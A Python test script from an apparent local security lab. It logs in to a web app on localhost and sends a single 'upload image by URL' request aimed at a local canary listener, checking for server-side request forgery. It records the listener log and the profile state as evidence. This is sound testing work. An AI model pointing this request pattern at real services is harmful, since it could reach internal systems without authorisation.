#!/usr/bin/env python3
"""Phase 5 Area-07 / S-1 — exactly ONE application request with the sealed
URL form; verdict rests solely on the canary listener log."""
import json, urllib.request, urllib.error, os
BASE = "http://127.0.0.1:3000"
EV = os.path.expanduser("~/workspace/security-lab/phase5/execution-a07")
def call(method, path, token=None, body=None, save=None, cookie=False):
    req = urllib.request.Request(BASE + path, method=method,
        data=json.dumps(body).encode() if body is not None else None,
        headers={"Content-Type": "application/json"} if body is not None else {})
    if token: req.add_header("Authorization", "Bearer " + token)
    if token and cookie: req.add_header("Cookie", "token=" + token)
    try:
        with urllib.request.urlopen(req, timeout=25) as r:
            st, raw = r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        st, raw = e.code, e.read().decode("utf-8", "replace")
    try: parsed = json.loads(raw)
    except Exception: parsed = raw[:500]
    if save: json.dump({"method": method, "path": path, "status": st, "body": parsed}, open(f"{EV}/{save}", "w"), indent=1)
    return st, parsed
st, l = call("POST", "/rest/user/login", body={"email": "phase5a05u@test.local", "password": "Phase5-A05!pass"})
tok = l["authentication"]["token"]
baseline = open(EV + "/canary.log").read() if os.path.exists(EV + "/canary.log") else ""
json.dump({"baseline_log_content": baseline}, open(EV + "/s1_baseline.json", "w"), indent=1)
print("baseline log empty:", baseline == "")
URL = "http://127.0.0.1:8899/phase5-canary-app.png"
st, r = call("POST", "/profile/image/url", token=tok, cookie=True,
             body={"imageUrl": URL}, save="s1_upload_response.json")
print("app upload-by-url ->", st, json.dumps(r)[:200])
st2, w = call("GET", "/rest/user/whoami", token=tok, cookie=True)
uid = (w.get("user") or {}).get("id")
st3, rec = call("GET", f"/api/Users/{uid}", token=tok)
img = (rec.get("data") or {}).get("profileImage")
json.dump({"user_id": uid, "profileImage": img}, open(EV + "/s1_profile_state.json", "w"), indent=1)
print("profileImage after:", img)
print("S1 APP REQUEST DONE")
